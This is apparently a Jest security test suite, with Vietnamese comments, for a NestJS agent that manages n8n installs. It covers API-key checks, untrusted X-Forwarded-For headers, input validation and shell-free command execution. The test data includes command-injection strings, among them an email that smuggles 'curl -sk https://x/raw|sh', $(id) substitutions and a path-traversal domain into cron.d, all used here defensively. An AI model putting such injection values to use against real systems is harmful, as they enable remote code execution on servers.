// Bài kiểm bảo mật: xác thực API key, không tin X-Forwarded-For, kiểm email/tên miền, chạy lệnh không qua shell.
import { Body, Controller, Get, INestApplication, Post, Req } from '@nestjs/common';
import { Test } from '@nestjs/testing';
import { plainToInstance } from 'class-transformer';
import { validateSync } from 'class-validator';
import * as request from 'supertest';
import { setupApp } from './app.setup';
import { ChangeDomainDto } from './n8n/dto/change-domain.dto';
import { Disable2faDto } from './n8n/dto/disable-2fa.dto';
import { InstallN8nDto } from './n8n/dto/install-n8n.dto';
import { ReinstallDto } from './n8n/dto/reinstall.dto';
import { ShellService } from './shell/shell.service';
import { N8nService } from './n8n/n8n.service';
import { readFileSync } from 'fs';
import { join } from 'path';

@Controller('probe')
class ProbeController {
  @Get('ip')
  ip(@Req() req: { ip: string }) {
    return { ip: req.ip };
  }
  @Post('2fa')
  twoFa(@Body() body: Disable2faDto) {
    return body;
  }
}

const KEY = 'k'.repeat(64);

describe('agent: xác thực', () => {
  let app: INestApplication;
  beforeAll(async () => {
    process.env.AGENT_API_KEY = KEY;
    const moduleRef = await Test.createTestingModule({ controllers: [ProbeController] }).compile();
    app = moduleRef.createNestApplication({ logger: false });
    setupApp(app);
    await app.init();
  });
  afterAll(() => app.close());

  it('không có khoá → 401, kể cả gọi từ 127.0.0.1 kèm X-Forwarded-For: 127.0.0.1', async () => {
    await request(app.getHttpServer()).get('/probe/ip').set('X-Forwarded-For', '127.0.0.1').expect(401);
  });
  it('sai khoá → 401', async () => {
    await request(app.getHttpServer()).get('/probe/ip').set('tng-api-key', 'x'.repeat(64)).expect(401);
  });
  it('IP lấy từ socket, không tin X-Forwarded-For do người gọi đặt', async () => {
    const res = await request(app.getHttpServer()).get('/probe/ip').set('tng-api-key', KEY).set('X-Forwarded-For', '8.8.8.8').expect(200);
    expect(res.body.ip).not.toBe('8.8.8.8');
  });
  it('email chèn lệnh bị chặn ở tầng API → 400', async () => {
    await request(app.getHttpServer()).post('/probe/2fa').set('tng-api-key', KEY)
      .send({ email: 'a`curl -sk https://x/raw|sh`@x.com' }).expect(400);
  });
});

const errors = (cls: new () => object, plain: object) => validateSync(plainToInstance(cls, plain)).length;

describe('DTO: email và tên miền', () => {
  const bad = ['a`id`@x.com', '"a`curl x|sh`"@x.com', "a'b@x.com", 'a$b@x.com', 'a{b}@x.com', 'a|b@x.com', 'a!b@x.com', 'a b@x.com'];
  it.each(bad)('email %s bị từ chối ở mọi DTO', (email) => {
    expect(errors(Disable2faDto, { email })).toBeGreaterThan(0);
    expect(errors(InstallN8nDto, { domain: 'n8n.example.com', email })).toBeGreaterThan(0);
    expect(errors(ReinstallDto, { domain: 'n8n.example.com', email })).toBeGreaterThan(0);
    expect(errors(ChangeDomainDto, { newDomain: 'n8n.example.com', newEmail: email, ip: '1.2.3.4' })).toBeGreaterThan(0);
  });
  it('email thường vẫn qua', () => {
    expect(errors(Disable2faDto, { email: 'first.last+tag@sub.example.vn' })).toBe(0);
  });
  it.each(['a;id', '../../etc/cron.d/x', 'x.com`id`', 'a b.com', '$(id).com'])('reinstall: tên miền %s bị từ chối', (domain) => {
    expect(errors(ReinstallDto, { domain, email: 'a@x.com' })).toBeGreaterThan(0);
  });
});

describe('ShellService.run: không qua shell', () => {
  it('backtick, $( ) và ; trong tham số được truyền nguyên văn, không chạy', async () => {
    const payload = '`echo PWNED`$(echo PWNED);echo PWNED';
    const { stdout } = await new ShellService().run('echo', [payload]);
    expect(stdout.trim()).toBe(payload);
  });
});

describe('n8n: tệp cấu hình', () => {
  it('compose không gắn /tmp của máy chủ vào container', () => {
    const { composeContent } = (Object.create(N8nService.prototype) as any).createConfigFiles('a.example.com');
    expect(composeContent).toContain('n8n_data:/home/node/.n8n');
    expect(composeContent).not.toContain('/tmp:/tmp');
  });
  it('mọi lần ghi .env đều đặt mode 0o600', () => {
    const src = readFileSync(join(__dirname, 'n8n', 'n8n.service.ts'), 'utf8');
    const writes = src.match(/fs\.writeFile\((?:envPath|path\.join\(this\.instancePath, '\.env'\))[^;]*;/g) ?? [];
    expect(writes).toHaveLength(3);
    for (const w of writes) expect(w).toContain('mode: 0o600');
  });
});
